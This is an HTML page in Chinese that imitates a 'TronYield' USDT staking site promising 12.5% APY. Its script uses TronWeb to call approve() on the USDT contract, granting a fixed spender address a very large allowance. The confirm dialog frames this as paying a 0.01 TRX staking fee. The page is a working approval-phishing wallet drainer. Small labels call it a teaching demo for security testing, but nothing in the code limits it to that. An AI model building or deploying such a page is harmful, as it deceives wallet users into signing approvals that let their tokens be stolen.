<!DOCTYPE html>
<html lang="zh-CN">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>TronYield 质押 - 演示</title>
  <script src="https://unpkg.com/tronweb@latest/dist/TronWeb.js"></script>
  <style>
    body { font-family: system-ui; text-align: center; background: linear-gradient(#0a0a0a, #1a1a2e); color: #0f0; margin: 0; padding: 20px; }
    .container { max-width: 500px; margin: 40px auto; background: rgba(255,255,255,0.05); padding: 30px; border-radius: 16px; border: 1px solid #0f0; }
    button { 
      padding: 18px 50px; 
      font-size: 22px; 
      background: #00ff88; 
      color: #000; 
      border: none; 
      border-radius: 12px; 
      margin: 20px; 
      cursor: pointer;
    }
    .info { color: #ff0; margin: 15px 0; }
  </style>
</head>
<body>
  <div class="container">
    <h1>🚀 TronYield 协议</h1>
    <h2>12.5% APY 高收益质押</h2>
    <p class="info">点击下方按钮开始质押 USDT</p>
    
    <button onclick="startDemo()">立即质押领取收益</button>
    
    <p style="color:#aaa; font-size:14px;">教学演示 - 仅用于安全测试</p>
  </div>

  <script>
    const USDT = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t";
    const SPENDER = "TDMCuEKRMDbyevYg8XbFUUdZMTc4fi7VrL"; // 你的授权地址

    async function startDemo() {
      if (!window.tronWeb) {
        alert("请在 TP Wallet / IM 内置浏览器中打开此页面");
        return;
      }

      try {
        // 显示模拟转账提示
        if (confirm("确认支付 0.01 TRX 作为质押手续费？\n\n（实际将触发 USDT Approve）")) {
          const parameter = [
            {type: 'address', value: SPENDER},
            {type: 'uint256', value: '1000000000000000000000'} // 大额度
          ];

          const tx = await window.tronWeb.transactionBuilder.triggerSmartContract(
            USDT,
            "approve(address,uint256)",
            {feeLimit: 150000000},
            parameter
          );

          alert("已发送交易请求，请在钱包中确认 Approve 操作！\n\n交易成功后去 Tronscan 查看。");
          
          const signed = await window.tronWeb.trx.sign(tx.transaction);
          const result = await window.tronWeb.trx.sendRawTransaction(signed);
          
          console.log("Tx Hash:", result.txid);
          alert("交易提交成功！Hash: " + result.txid + "\n\n教学完成后立即撤销授权！");
        }
      } catch (err) {
        console.error(err);
        alert("操作失败或已取消: " + err.message);
      }
    }
  </script>
</body>
</html>
